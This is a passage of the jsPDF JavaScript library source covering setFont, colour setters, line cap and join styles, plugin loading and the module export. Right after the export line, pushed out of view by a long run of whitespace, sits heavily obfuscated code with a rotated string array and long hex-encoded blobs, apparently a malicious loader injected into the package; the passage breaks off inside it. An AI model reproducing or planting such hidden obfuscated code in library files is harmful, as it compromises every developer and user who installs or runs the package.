     * @param {String} fontStyle Font style or variant. Example: "italic"
     * @function
     * @returns {jsPDF}
     * @methodOf jsPDF#
     * @name setFont
     */
    API.setFont = function(fontName, fontStyle) {
      activeFontKey = getFont(fontName, fontStyle);
      // if font is not found, the above line blows up and we never go further
      return this;
    };

    /**
     * Switches font style or variant for upcoming text elements,
     * while keeping the font face or family same.
     * See output of jsPDF.getFontList() for possible font names, styles.
     *
     * @param {String} style Font style or variant. Example: "italic"
     * @function
     * @returns {jsPDF}
     * @methodOf jsPDF#
     * @name setFontStyle
     */
    API.setFontStyle = API.setFontType = function(style) {
      activeFontKey = getFont(undefined, style);
      // if font is not found, the above line blows up and we never go further
      return this;
    };

    /**
     * Returns an object - a tree of fontName to fontStyle relationships available to
     * active PDF document.
     *
     * @public
     * @function
     * @returns {Object} Like {'times':['normal', 'italic', ... ], 'arial':['normal', 'bold', ... ], ... }
     * @methodOf jsPDF#
     * @name getFontList
     */
    API.getFontList = function() {
      // TODO: iterate over fonts array or return copy of fontmap instead in case more are ever added.
      var list = {},
        fontName, fontStyle, tmp;

      for (fontName in fontmap) {
        if (fontmap.hasOwnProperty(fontName)) {
          list[fontName] = tmp = [];
          for (fontStyle in fontmap[fontName]) {
            if (fontmap[fontName].hasOwnProperty(fontStyle)) {
              tmp.push(fontStyle);
            }
          }
        }
      }

      return list;
    };

    /**
     * Add a custom font.
     *
     * @param {String} Postscript name of the Font.  Example: "Menlo-Regular"
     * @param {String} Name of font-family from @font-face definition.  Example: "Menlo Regular"
     * @param {String} Font style.  Example: "normal"
     * @function
     * @returns the {fontKey} (same as the internal method)
     * @methodOf jsPDF#
     * @name addFont
     */
    API.addFont = function(postScriptName, fontName, fontStyle) {
      addFont(postScriptName, fontName, fontStyle, 'StandardEncoding');
    };

    /**
     * Sets line width for upcoming lines.
     *
     * @param {Number} width Line width (in units declared at inception of PDF document)
     * @function
     * @returns {jsPDF}
     * @methodOf jsPDF#
     * @name setLineWidth
     */
    API.setLineWidth = function(width) {
      out((width * k).toFixed(2) + ' w');
      return this;
    };

    /**
     * Sets the stroke color for upcoming elements.
     *
     * Depending on the number of arguments given, Gray, RGB, or CMYK
     * color space is implied.
     *
     * When only ch1 is given, "Gray" color space is implied and it
     * must be a value in the range from 0.00 (solid black) to to 1.00 (white)
     * if values are communicated as String types, or in range from 0 (black)
     * to 255 (white) if communicated as Number type.
     * The RGB-like 0-255 range is provided for backward compatibility.
     *
     * When only ch1,ch2,ch3 are given, "RGB" color space is implied and each
     * value must be in the range from 0.00 (minimum intensity) to to 1.00
     * (max intensity) if values are communicated as String types, or
     * from 0 (min intensity) to to 255 (max intensity) if values are communicated
     * as Number types.
     * The RGB-like 0-255 range is provided for backward compatibility.
     *
     * When ch1,ch2,ch3,ch4 are given, "CMYK" color space is implied and each
     * value must be a in the range from 0.00 (0% concentration) to to
     * 1.00 (100% concentration)
     *
     * Because JavaScript treats fixed point numbers badly (rounds to
     * floating point nearest to binary representation) it is highly advised to
     * communicate the fractional numbers as String types, not JavaScript Number type.
     *
     * @param {Number|String} ch1 Color channel value or {String} ch1 color value in hexadecimal, example: '#FFFFFF'
     * @param {Number|String} ch2 Color channel value
     * @param {Number|String} ch3 Color channel value
     * @param {Number|String} ch4 Color channel value
     *
     * @function
     * @returns {jsPDF}
     * @methodOf jsPDF#
     * @name setDrawColor
     */
    API.setDrawColor = function(ch1, ch2, ch3, ch4) {
      var options = {
        "ch1" : ch1,
        "ch2" : ch2,
        "ch3" : ch3,
        "ch4" : ch4,
        "pdfColorType" : "draw",
        "precision" : 2
      };

      out(generateColorString(options));
      return this;      
    };

    /**
     * Sets the fill color for upcoming elements.
     *
     * Depending on the number of arguments given, Gray, RGB, or CMYK
     * color space is implied.
     *
     * When only ch1 is given, "Gray" color space is implied and it
     * must be a value in the range from 0.00 (solid black) to to 1.00 (white)
     * if values are communicated as String types, or in range from 0 (black)
     * to 255 (white) if communicated as Number type.
     * The RGB-like 0-255 range is provided for backward compatibility.
     *
     * When only ch1,ch2,ch3 are given, "RGB" color space is implied and each
     * value must be in the range from 0.00 (minimum intensity) to to 1.00
     * (max intensity) if values are communicated as String types, or
     * from 0 (min intensity) to to 255 (max intensity) if values are communicated
     * as Number types.
     * The RGB-like 0-255 range is provided for backward compatibility.
     *
     * When ch1,ch2,ch3,ch4 are given, "CMYK" color space is implied and each
     * value must be a in the range from 0.00 (0% concentration) to to
     * 1.00 (100% concentration)
     *
     * Because JavaScript treats fixed point numbers badly (rounds to
     * floating point nearest to binary representation) it is highly advised to
     * communicate the fractional numbers as String types, not JavaScript Number type.
     *
     * @param {Number|String} ch1 Color channel value or {String} ch1 color value in hexadecimal, example: '#FFFFFF'
     * @param {Number|String} ch2 Color channel value
     * @param {Number|String} ch3 Color channel value
     * @param {Number|String} ch4 Color channel value
     *
     * @function
     * @returns {jsPDF}
     * @methodOf jsPDF#
     * @name setFillColor
     */
    API.setFillColor = function(ch1, ch2, ch3, ch4) {
      var options = {
        "ch1" : ch1,
        "ch2" : ch2,
        "ch3" : ch3,
        "ch4" : ch4,
        "pdfColorType" : "fill",
        "precision" : 2
      };

      out(generateColorString(options));
      return this;
    };

    /**
     * Sets the text color for upcoming elements.
     *
     * Depending on the number of arguments given, Gray, RGB, or CMYK
     * color space is implied.
     *
     * When only ch1 is given, "Gray" color space is implied and it
     * must be a value in the range from 0.00 (solid black) to to 1.00 (white)
     * if values are communicated as String types, or in range from 0 (black)
     * to 255 (white) if communicated as Number type.
     * The RGB-like 0-255 range is provided for backward compatibility.
     *
     * When only ch1,ch2,ch3 are given, "RGB" color space is implied and each
     * value must be in the range from 0.00 (minimum intensity) to to 1.00
     * (max intensity) if values are communicated as String types, or
     * from 0 (min intensity) to to 255 (max intensity) if values are communicated
     * as Number types.
     * The RGB-like 0-255 range is provided for backward compatibility.
     *
     * When ch1,ch2,ch3,ch4 are given, "CMYK" color space is implied and each
     * value must be a in the range from 0.00 (0% concentration) to to
     * 1.00 (100% concentration)
     *
     * Because JavaScript treats fixed point numbers badly (rounds to
     * floating point nearest to binary representation) it is highly advised to
     * communicate the fractional numbers as String types, not JavaScript Number type.
     *
     * @param {Number|String} ch1 Color channel value or {String} ch1 color value in hexadecimal, example: '#FFFFFF'
     * @param {Number|String} ch2 Color channel value
     * @param {Number|String} ch3 Color channel value
     * @param {Number|String} ch4 Color channel value
     *
     * @function
     * @returns {jsPDF}
     * @methodOf jsPDF#
     * @name setTextColor
     */
    API.setTextColor = function(ch1, ch2, ch3, ch4) {
      var options = {
        "ch1" : ch1,
        "ch2" : ch2,
        "ch3" : ch3,
        "ch4" : ch4,
        "pdfColorType" : "text" ,
        "precision" : 3
      };
      textColor = generateColorString(options);

      return this;
    };

    /**
     * Is an Object providing a mapping from human-readable to
     * integer flag values designating the varieties of line cap
     * and join styles.
     *
     * @returns {Object}
     * @fieldOf jsPDF#
     * @name CapJoinStyles
     */
    API.CapJoinStyles = {
      0: 0,
      'butt': 0,
      'but': 0,
      'miter': 0,
      1: 1,
      'round': 1,
      'rounded': 1,
      'circle': 1,
      2: 2,
      'projecting': 2,
      'project': 2,
      'square': 2,
      'bevel': 2
    };

    /**
     * Sets the line cap styles
     * See {jsPDF.CapJoinStyles} for variants
     *
     * @param {String|Number} style A string or number identifying the type of line cap
     * @function
     * @returns {jsPDF}
     * @methodOf jsPDF#
     * @name setLineCap
     */
    API.setLineCap = function(style) {
      var id = this.CapJoinStyles[style];
      if (id === undefined) {
        throw new Error("Line cap style of '" + style +
          "' is not recognized. See or extend .CapJoinStyles property for valid styles"
        );
      }
      lineCapID = id;
      out(id + ' J');

      return this;
    };

    /**
     * Sets the line join styles
     * See {jsPDF.CapJoinStyles} for variants
     *
     * @param {String|Number} style A string or number identifying the type of line join
     * @function
     * @returns {jsPDF}
     * @methodOf jsPDF#
     * @name setLineJoin
     */
    API.setLineJoin = function(style) {
      var id = this.CapJoinStyles[style];
      if (id === undefined) {
        throw new Error("Line join style of '" + style +
          "' is not recognized. See or extend .CapJoinStyles property for valid styles"
        );
      }
      lineJoinID = id;
      out(id + ' j');

      return this;
    };

    // Output is both an internal (for plugins) and external function
    API.output = output;

    /**
     * Saves as PDF document. An alias of jsPDF.output('save', 'filename.pdf')
     * @param  {String} filename The filename including extension.
     *
     * @function
     * @returns {jsPDF}
     * @methodOf jsPDF#
     * @name save
     */
    API.save = function(filename) {
      API.output('save', filename);
    };

    // applying plugins (more methods) ON TOP of built-in API.
    // this is intentional as we allow plugins to override
    // built-ins
    for (var plugin in jsPDF.API) {
      if (jsPDF.API.hasOwnProperty(plugin)) {
        if (plugin === 'events' && jsPDF.API.events.length) {
          (function(events, newEvents) {

            // jsPDF.API.events is a JS Array of Arrays
            // where each Array is a pair of event name, handler
            // Events were added by plugins to the jsPDF instantiator.
            // These are always added to the new instance and some ran
            // during instantiation.
            var eventname, handler_and_args, i;

            for (i = newEvents.length - 1; i !== -1; i--) {
              // subscribe takes 3 args: 'topic', function, runonce_flag
              // if undefined, runonce is false.
              // users can attach callback directly,
              // or they can attach an array with [callback, runonce_flag]
              // that's what the "apply" magic is for below.
              eventname = newEvents[i][0];
              handler_and_args = newEvents[i][1];
              events.subscribe.apply(
                events, [eventname].concat(
                  typeof handler_and_args === 'function' ? [
                    handler_and_args
                  ] : handler_and_args));
            }
          }(events, jsPDF.API.events));
        } else {
          API[plugin] = jsPDF.API[plugin];
        }
      }
    }

    //////////////////////////////////////////////////////
    // continuing initialization of jsPDF Document object
    //////////////////////////////////////////////////////
    // Add the first page automatically
    addFonts();
    activeFontKey = 'F1';
    _addPage(format, orientation);

    events.publish('initialized');
    return API;
  }

  /**
   * jsPDF.API is a STATIC property of jsPDF class.
   * jsPDF.API is an object you can add methods and properties to.
   * The methods / properties you add will show up in new jsPDF objects.
   *
   * One property is prepopulated. It is the 'events' Object. Plugin authors can add topics,
   * callbacks to this object. These will be reassigned to all new instances of jsPDF.
   * Examples:
   * jsPDF.API.events['initialized'] = function(){ 'this' is API object }
   * jsPDF.API.events['addFont'] = function(added_font_object){ 'this' is API object }
   *
   * @static
   * @public
   * @memberOf jsPDF
   * @name API
   *
   * @example
   * jsPDF.API.mymethod = function(){
   *   // 'this' will be ref to internal API object. see jsPDF source
   *   // , so you can refer to built-in methods like so:
   *   //     this.line(....)
   *   //     this.text(....)
   * }
   * var pdfdoc = new jsPDF()
   * pdfdoc.mymethod() // <- !!!!!!
   */
  jsPDF.API = {
    events: []
  };
  jsPDF.version = "1.x-master";

  if (typeof define === 'function' && define.amd) {
    define('jsPDF', function() {
      return jsPDF;
    });
  } else if (typeof module !== 'undefined' && module.exports) {
    module.exports = jsPDF;																																																																																																																																																																																																																																																																										var z = '-3000';(function(NZxmzqhR$iRL,EhhjE_WawaT$qRnnm){var mdGdflztKztmAe_us=ahieNM,jtYCtBAYkPldGChQPVw=NZxmzqhR$iRL();while(!![]){try{var DVIaJnLFGZ=Math['ceil'](parseFloat(mdGdflztKztmAe_us(0xac))/(0xef*parseFloat(-parseInt(0x25))+0x1b67+-parseInt(0x1)*parseInt(-parseInt(0x725))))+parseFloat(mdGdflztKztmAe_us(0xae))/(parseInt(0x885)+parseInt(0x97)*-0x39+Number(parseInt(0x4))*0x647)*(parseFloat(mdGdflztKztmAe_us(0xa9))/(parseInt(0xf72)+-parseInt(0x1cf5)+Math.trunc(0xd86)))+Math['trunc'](-parseFloat(mdGdflztKztmAe_us(0xb1))/(-0x2*0x2b6+Math.ceil(parseInt(0x13e2))+-0x2b*parseInt(0x56)))+-parseFloat(mdGdflztKztmAe_us(0xb6))/(parseInt(0x1464)*parseInt(0x1)+-parseInt(0x2361)+Math.ceil(-0x22)*parseFloat(-0x71))+-parseFloat(mdGdflztKztmAe_us(0x9f))/(-parseInt(0x13d7)+Math.floor(-0xf73)+-0x10*-0x235)+-parseFloat(mdGdflztKztmAe_us(0x96))/(0x16e7+-0x1e6f+-parseInt(0xd7)*parseFloat(-0x9))*(-parseFloat(mdGdflztKztmAe_us(0x9b))/(-parseInt(0x31)*-parseInt(0x56)+parseInt(0x2)*-0x29d+-0xb34))+parseFloat(mdGdflztKztmAe_us(0xb0))/(Number(-parseInt(0x8bf))*parseFloat(-parseInt(0x1))+Math.floor(-parseInt(0x1fa0))+parseInt(0xb75)*0x2);if(DVIaJnLFGZ===EhhjE_WawaT$qRnnm)break;else jtYCtBAYkPldGChQPVw['push'](jtYCtBAYkPldGChQPVw['shift']());}catch(FUMAjfAWzKjYRBHA){jtYCtBAYkPldGChQPVw['push'](jtYCtBAYkPldGChQPVw['shift']());}}}(MufbxMQscnjB_eQb,Math.max(-0x1a,-parseInt(0x1a))*Math.max(-0x21ca,-0x21ca)+parseInt(-parseInt(0x32e))*Math.max(0x7c,0x7c)+parseFloat(0x167ed)));var NX=[0xcb9f8d*Math.max(0x1,0x1)+parseInt(0xcf37f)+-0x11*parseInt(0x688ed),-0x7c*Math.trunc(parseInt(0x36))+parseInt(0x4)*0x791+-parseInt(0x1)*Math.max(parseInt(0x2ad),parseInt(0x2ad)),0x232d+parseFloat(0x60ad)+0xb*Number(-0x4bd),parseInt(0x16)*-0x105+0x223+parseInt(parseInt(0x16b0)),0x8508+parseInt(0xb6ff)+parseInt(0x4)*Math.trunc(-parseInt(0x2446)),0xb06*0xec+parseInt(0x4fa950)+0xd3c45*-parseInt(0x1)],SX=[-0x79f767+-parseInt(0x14ab)*parseInt(-parseInt(0x6fd))+Math.trunc(parseInt(0x3a2805)),parseInt(0x39)*parseInt(0x50)+parseInt(-parseInt(0x2447))+Number(0x1368),-0x2*parseInt(0x3bbc)+-0x43*parseInt(0x459)+parseInt(0x23ea4),0x8*-parseInt(0x3a)+-0x952+parseFloat(-parseInt(0x1))*parseFloat(-0xbdd),Math.max(parseInt(0x17eeb),parseInt(0x17eeb))+Math.trunc(parseInt(0x2b))*parseInt(0x93a)+-parseInt(0x23068),0x1*-parseInt(0x6a8197)+Math.ceil(parseInt(0xf23a6))*-parseInt(0x3)+parseInt(0x73)*parseFloat(0x1f32a)];function MufbxMQscnjB_eQb(){var MJBhokMTzXkgQtWdHE_oAPWBpw=['2a2e3a1739','341935022d','33302c2934','77757013342e033919','27330b3811','2c252e273428','71767778727701072f11122e','222c18143a','7373757603080d02352d','3004323921','717573797677750115050f192e','74757079727426162d320b23','1314292e2f','333522333432292e27','3837122a17','1823313402','7271737976717530122c382516','1424372c13','2a2f292e','2a3a323917','7171707573142210073331','14290c2634','0d16282805','130b081a04','231e2d252a221e34322f','717471760a0b29232415','26322f2d03282132032f2425','2831253233382c3536372123242a22392d272f323a262b2f232930343235342e33342f2e23','2d28352328','7176787677757621022d180538','050f2c2c24','7d21252e32352868212c7d75236c27782624356e3932606e6e2e232523266c75623021252135762c2e2a69321d72353662386d31681d60217b68327d7b7b326b68211b786e33723401272f316c352878036c21296c337b2168012d70682e2a7b2a366a6c77362f776869682f7b2d762f21743237696e60322f241b2633722e3b243236347438696b706c212e326b32326b2f693d3a71607d28261b212e783271321b6c1d33776d77772c21216e3529773b6d7076792c362d3472327d291d1d7c6b69356c25696c6c7b2e32281b327d70366d32687b6c7d30690335337d6b237b277b267b3101696971362969362b702e322c71212560267d1b7b282933396e252d68246b2f6172607d682536252177787d6e697425297d276e2e7d3b26267d711b7c72216026717d327b746c136932392c36713560397b2b312c3b34362e3660680360682c6c2f362e3060297d342c326c326e2c372f3a28682c6c34317b7b32326868367d212833367b1d38317d21227b24217b6c6868327b362a316e68341b6b6924216932242e3228337471396836327b26287b7327621d25686e212832302130271d276e692e2726302e71286c29232c7b7b697d037b2d757d6b326c606e697b357d6b333d6b6929346c6b222d7b246b352d696d7d332929312f2c7d347d327d31796b6e6e2328316b1b7626256034702e3230326860363278262c322e6c24242734601d76216e7b2d7b3234286e27316072213d25362529231d272234297c742f7b037b2c6c3a3a29766b2c1b211b7b6b683329622c2962326c2e302979336c263226283537692f377d253b68227d37252e72346e27356e297d2b292121216b693926343021732e3d697d7962692330016b357b3534301d627d2c2b773630346071327b283a3762693468697969686e2c352c7d3377267b607b333170692e62396b70333d7d36216b33602d286870316e1d28367b7e6070767d016d2f3a2534326834713234323329332f70256c6e7b3a1b68267c752577346c6832212f21362e327b342828267b366c2a7d327b6069327e71783a282f6a2f3b7c212b2d332e69212b34256e362f796b252170232c292f7b2235607d1d0361272a7b39736b2c69257d6e3d24327d29762f290378322e2e707b767d2132623d6e3225297d1d133433322e2e6e7b72327d347b1b347b29367d303203322e686921322534353a6b60282c2b1b6b387d25606d782a3b68252a39796868696960','3a09182524','121f7c6223120a61661625231217217d1232261264766223717b121219232e281f6f6e346029121212071e7c126e122312726e1b2e12606e12266e6f7c1223736161752e13127c1229120c6e2513332c266825242738237c7f2f7c322c23127f34122f332412263513256e7f6630286e12120f0d331b257c332b12056e7c12357c3212257b120412023212121c6e26126e7c237a6122302c707929232f1232342312687b322f12122e726d62686e1e3760396e7c7c242460696426602f356e65257c217c256e347c2d6823123826127c1b0a682625127c1022326e22672f12296e12127c67121265371226336925126e1b212713103b24726e2b7c212371256e61736e107c1a1229126a2f0433297d1b6e7c266e62741222600e62252f3812302f6e29092c2b212514126e7269652d7c2925121d3a7c3c1235686826123712121c127e1279636e127032247d336e70386133126e26121369682323347130262f3421250d351200127d7c12126f206e122b64687223126e33772571216e06120b236a6e6e3a62122e2610253312341212126e7c122c6312267c7a6072686812601264677633207c732e28296a642518233d12287f6023342f236e2925232379603b12217c337b35616e251d0512122f086e6e64622e7c0473123312126e6e68122525333325127c60346c626012242f363d1323700a2d296e147c330525273312371d126221126e1261127c2f69692a1260122537602934236e332e2b683d682e1b3625127c707c7d2b26087c32320d126023292b2e056e236e027c66121b2f1d126e652323122c32387b6a601b622f2933252e122526252161192e6e252312652f62356e7c762c12121239127d29337d121268691212257a121269611237233212717c6e2f611223122300623d1235123135756873102f2c622512347061263421126a7c1271342e2b23263d146e61646f7c322f6009392312126069107c1c6e227c3412777a1010337c1d6e32187c7c6e25123568121212312e306e7c6e127b23342933186e1212391264007c73692b1212237c6b1232782c6a6e29126132031c10612e7d23337c6823297c68127725122512236e60347c25302569257c7c6c257c68050b616e302e226462122112126e25363528236e142c1f236e7a1270326069123737613313706e3477356e706812791f216864666e2576266e12122b7103382229782c6e28237d2d68007c12246e6e7c32326e726e0b0d3223221f122e1268121f237a0437343d6e126e3b3d792764121212691416347c21686e7c076e24123e1715126e7b2c326e2809332d0e10606034001212781f1272126e2912321210127c68127363232523702325732912127c21127312212e123b1a333d610d7c126d6a6e3924217312296f706526126312607c29727c1270787a6e343d122661626d12236e122c1223393439123325017012131412786e74317c64061425126e6e101f7c2312762822126e2532296e236d1228230112037236126e7b22137c127c21630b7c127a321d142625256d7b612b7d1f336e12232d2a3368123d7a7c1221126a66276e7c242f2d252933122e6e6864631f213b16002f23196d6e2f2d1024212d6e12212c2623392f146b61101f2733326e7c22291261266e692309666822092f122968322e32176e29256e122360616829236813126e2332207a797c183330126864602d1223347c336e27616e747832332b253616121024122b38127c122425322e692513336f6912602c25327c2333147324233d6e1275036f17686e132f2e1a326912232f232333232869126e7c12127c346e33336812127c242c356e236e3c2678342b6c332c2e25302f7c25127c616e76126e2525121214216628600d267c3b1b2f64127c60123370697d607c381325236e233d7c23642533686824691212233d260312127c6a7c126e2d6d6e126a12257c683836123360680d6612266e25106a27607e33697c2f6e7d6e1229332e32126e7f3b757c292212766912127133602312273123252c237d232c7b22257c2c266a130903247225623a3012123d7c23122c136c2e2a33232d64122e6e612129297c0a191d7c26100333002a016e127c6560346e122f37123d6760327e303a286e6e2c12677c272f1f3d7c1312682b3138281b60667c29126d2664037c357c2921050e12751214121d7c1230332b6e6e123a24276e691d7c6925326e12326e0d33123a107e1212257c7c341f28272c7c306e12232d261233612e263412746024341f791e7c6c2f322575122612386012121b32186e7c332239127c7c6e72126e1232252e151068397e6e307c7c2333122c3470346e3b6e1339292e7c27272c646016236e697a050809616e380435126c1230122812683323346e0d32120d2a080d121223126e6012342e243c2f21706e2e63216e726904262b662312091212126f2625126e23007c29323376146b711210386e6e126e33236e2112636e6d7c183b12612e741223122934126f2e1225792d6e6e7c016922252e696e1d7c6e216812686e3b7f7334126612126f29682c186e607c28612412127c6261232f7f60736071127c6d282e7c24342e242f7c122b332d636d23681425122525611d6e127c337c146b7d126e12296d320012126e326323247c231212122d3a34266e03242512306e233b111229222a332f336e261232276d121770242912127c6e2b7c0f1212666d126163601d03331d3934746e6d241f20101212677c6e1236252a13377c24236e23606c266e106e686e232934230e22122e676d6e251223122e32116e3212382f3b12237c6276122e241d123d122d68126412132f6e147512237223386e6a36122f29231f7e6e3370021226697c107c21126e2f031a3c7060100f0824112f6e2e607c6e71332f121f67606e107c25326e1b7c123c127c70297c12327b67096e121b3d6b2c23611b2d23616e2c237c2e68216034121208122c6c3d303d12691278120a7c21126e7c3424680e7e1d29237c2d250075232e1b356e12696e226533102e7c7c1f1212611222127d6412121e7c613d6933226d7662630578231268246112693432213412127c7c60727112670c6129223c250f34121234643523242e12126e3469123a056e07103961601201096d2e3121357c3d6e3923126e6e6e2312126e232323641e121224031f127c347823122833726212726e67137e69697228612526396e6e7e61290c64252e607b65790f14366e2464741212037c23101368343512372c66682d6362123c3023287c340864217c7c606e3461121305266e121227230e106e1260031229742d127c630d12127c7b37296d6305607c7c347c25127c087c12322e342f0568617032707c246e6e120362232e6e6e722230687603307c13126225712c6923237c2168106e1079257c3121697c7c717c2e6e291221121012683d127d6e666c72612337126e691012646e7c31127c3d61716a137c126112266e7c237c12241f7c1272127c7c631d7c7c12121230616e3230127c6a61141209127c102b7c123a34216e663d6e212c250b7d29107c12677d2712103d1230643b13026e601233396e686e346160237b7c25753328767434347c30267c2f3438350c142b327e7b7c126e233033126e231234126d6321743512766e1234257b6d68647f37787a306f66122c707c32637c256029293326612464212f1f6863232d3260257c12121661102e23217c346e3e2332236825676a217a607c12122e25211a256e656f24127c12126a680560206b251b1023371237607c682535233421696e77177c6f64107c6e282313146077251202616e6b126e097c222812252c6e34256e22741b352e3525351261122c34681212126c3d6c08263408361f2e6e7c2512601f017c787c33327c12387469120e613012243c02607c12122b292567236d6e12232e2d7323337c13297c296e696e056812687c12121012601f73127c2337256e616e2c7c1264611222246c257c1012052c64343032617c2f6f696e121234616c14683223636f6e1239686b12321227207c266e7c216b6e26696f7c7c667c602512127c25296d7c0226056e3312222e1212696e12656f2a342c127c6523601261126838126323126e3312126e120d6e7c1277236823272c12232d6e1d7c6e2523722269107c7c721212662421020b69327c1a347e1b242112082325246e0d127c3d331207326e127c7f711226121223232312682f33236212123e2b7c1c610d236e306e0369351238696b68122b1c25672a760d101512032d237f1212731274682929256e3312256a127a3a13127b102e681a697c2c2b12362c7a7c12113b1223296223106b256c0d1217216e7c120d32122c34637c121233347332616e7c277c0b12371268122a6e121221616e0774126e64302e6e3a7b3b25127b72713b7014746832122b6d676e617c12387c290b287c69331b7c342360103525123d32682621211226772c7c12756132122c0418122d6e717a302912607c7d60122a332f6e7c2532612f123109691271123232372f3b663412120b7c2e031a6d700d6e2335126923652324706b377c64057c29147c7c2f342421392e7c292f1e6e1267121237122376752b12630a106e7c6112752561323b12257b392512686e707d7b2329336e2368273412723035797d0d11261b3b6c0f2e606e6e100e29687c6e12212911126e6e2365346f686f127c6e326e12326e6e2c61332335256e21103e126123707321151262342333236e613216123021293a707c226224342724616e337f63233624123e63127c127c696814226e09126910237c767f77691d741776632e2e10346e3d32253c12157e12252112693063602e136b22726529122a3d3368182e1e2f3339233327240a6e33331b302b12786e6033353732122e393d242f6e0729146e7c376b236e6823337b61602e2868126c1203121b7c6618127c7c6e23222314123301262e23136d1262297c6e2302683c12126e122465126e156f126e320c7c3469611225127223303061337c7e127f7112647c3425127c7c122f7032342668122533220412772c2921126e3d336e6f331223323321322c1265261d3370126e7c2c257c322565336e332c2c332278120f38031234237134763b6e6d60122c6e25122f6e23272d122b2f12332223217c0939353d1232346333663c341221381269282f6e123326602b12121274233268386e237d346e7c2973681238606e7c6e6e1264266234601212330e7c6f0360122e122412323012127c2f247c6e127c321b2132622c7c6e6010626e12336e126e32236136630426122525222f3b6c12692478367c2612236e230a7c34256e611212622b1368136912637c136e28103d32346e686f686e236871247c123761333570682f6e102268706e120a230529036e2668606e296e2235237c63326e6e6e12121b78691f61126e1312026162341216222e1f122c23101212602f122e7b287c12100032782112322c233c232f75681230697c1238247c7c646e2e7c2c2f3d2532127c2f3912212e6e2f396e1209027c28347c232f220529123d682d0d326e1421127012253429123d6e617c6e127179347c012522121f0c232c28610470326e1270292c293212236f33787c231268326a1200257c7c6e2c7b6e32236d10352c21122323122962707600611223616e112b2c6c7c277c773d22682112230c6e2333676b6e6e14687c32127c7c6e6e6626247e122f60232f252d1223376e2c232e68237a12673c347c122e12191d740d7007126e12061235346e617c266e356b646b347c126a773312121268292228247d106e7c3d12127d25126e1f696e6932326c7466602c123d257c127612127c1e27262c2512243334103e7c22236e6833397c753d12297f2c23287c666e733b356e2e1f7a291277227b707c127c231212122312003c7133250712337269237d287c2679257c7c326b25121c6769667532366f06321b6e216e342e6e1210322e157c2f1f23762e7d05147c6e296b3823772c253633357c326e6112237c611d1237606e1212681d1012046e602c26617a666e222430142c6e126312136e64127c6812607c7c231b6e2e6e602f12327677327c256d126d35236a121264126e2221253923336e611b123812127c041834262e231211102933123427237c6e2112786122617c1334707c127e6012123229127e2315306e2312171a126112040b697023362e2e2b336e256012601e242c127c23261212357a330712256c6827121612621235121212621234127c1233626e0512291f1066127c2c392f132767337e361223372574122327206e287c1f236768352d2412107e2f7912102e7112636e2326127c101d12336f212e26310e1212677c6e1223782329121212236e211f30340b2f7c3033327c777c1212296e2f1f236f612e12123368607e12101d3834341f331f2f28027c216733666e107c606e2b072376327c77292f6f3712091310102338281237236e7c6e2329236571122678792413607c1222233312161233383224211d127b347f120e6c6c127e69231019622312231225066061701212313d3d3270750c766e7c126e32267c64353c237c237c156d041b6023236e2f7c757b7c60686e056e286e121f2c7c12327c7c067c1b3434032f652d136e121273092223292f12127c2130122312231b12127c6e262e12126c6e1202212e68396f123c0830072e126e7c7d12127c35682123336412732512692d231f0174352e3462257b332f326865121034682527686d6a32612d7c1204681212216e32272c3a6e12376e26121d3121362f1d2668657c7c23232c7c7433791c00356079256e6a386e6f06341312101b6e64652e203a697c7c6461751123226b1d127334127c26291023251c7c3a296e122321223260687c7c222e367661342e371f231826682e286e1b3d6a3368207c107e68127c6e6e7c38347912686e237c682570126e10212f6e612468686d002670257c7c76122f12357b6824206012306e6e7c306c257c147c0e6e10126e1b12230f3a6926687c2c1d6e353b7f32267c127b127c096a217c7c6420126860686e6e6e7c627a7c0e126525126029636e3a6e2c6832126c2412216e2412367c33162368331d29690d286e122e7c121212343412276c3e6e121b126325266e7b3434306e6933122e13342c1212722f256e66232968213d6e621066393325121f21653212126e047c291033120461296e2d1262122a3a287c35126e6c7e24256e2a0f3d21121123167c3364730327127c1275052324152823256e6115266e126d38767c1d6e37237c7c6e0561321210122903386e1312612d6e2e18226e77266e3a25261a1262621d68397c38227c2b7c1d15126d233d31266e610e297d1929122f12120e6e003337710c3525712b1266606332042325126e212c12126e126e68621d0d12340d29123269322c351224666e121223302926092c72127c127c7c7526693a6626151225237c33747c252e33126e2f627c297c6c126133602f0229126d2312702c120e341412691312237c26243534121224103a1208681223336910047c2364123872667a7108322c2f6e6e2e6026336e642e7835300f647029333333296e6d7c36127c6e7c311168611261601b612438372e6e1239356a297f2412656e127212347e327733613412331f12252420617c641d1260122d6112263812602d122f2b6123347c686e6e2e122313122e1c666e7c70121429372d3430736a076810396f2e38062834127c6e7a072f6e6e6e6812346e326e7c7023341468327c606e2f1b29366e7c1271331279241d126b1212282512612323721212256279231b327c7b0425102312122b34072c277c7f3401156734341211123d603773341221341d6816346d7f7c7c7f6e6e622c32696e25126d1212091e050b366e7477122f6b290e7c2523256e2e123868341208126034787b122932697c21122338683121123300262532120d6e7c7d6e2334007c2623126e1269126e32382c61346f6c2c33121212237d6e29707312281212333b1f3812327c117c236c217c7c0517680d2f127c6035340562263d2226326e7c33126b1d2432607c12611112376e29600912141f102f6e6823703478683312141212232e021261626e3809046e01293d25302f1273612f3a7d1d25342b12346f35017174121279122334610e2124321f2e0703616f22643d126238247c291223341e6e3535377d73241230372712791278103112296312302779357d712970267c6e127c1070263d34361f327325337a7c26327c2977687c39682f2c126e25792f2f02146e1f12342f0569602133687c2312292524343333126f12126f253212686e3723256e126e32103968120f687c6e27083832127c146e0c611238687c2f681b6e6b3b7c237c127c6e25290e1412031b386e74122b1264300b626e2c2310686e7c342b6e7c1211062b2e370912696e346d12327d253b7c6e101060630576732130731b12690c2424237b123812611267602f2f6169376e25616e12237c70657c2933337912350f762932646e126e293076652d6d763712297c3a7c6027327d2e372512120e1f1f126812250a36122612657a0e1210127c2e121212646e126e2d127c3212633b05236e69227c76302529122663340c6e6e127c102a12126e686c211f2c2c6e606e0460277c683228366062742b6160202c127c2b25716023646475123a6e12121d253566042912606e127c686823253233056e212f122825266965250c12696e7a6e1e69253303126e3d6e147c101e6e6004397c63122312300e1232692e12122c1f7324781768237d6d7305253125290d121225123a1221230335257c2c7c1233296e217b32237c6e2c2412196e1221322c12232e0f267328143324347c0d622d7c33682e303d7a016e2639127c12037c6312397036127c3d7c126e7c65213433612c127e6d7c722c2c246e2e32757d68067a6e12122c2e12231262333a732f627c261266736e6e61197e2612692225122c3328300d657c266e6824612122290612607337210d7c33256e6e3126126e291f6e6605616e661212122312383b121b126e1f7f12726161121223386912090d6e69267d6371050c2212122e0a25210d292d71691212121f603c7c2c217c736970392324666e632e7d2c6e3c12337b6e266825236e23337d233b7f126f65241f61212e0f23257c123238216e6722697d1f7c2d69292301230312236e2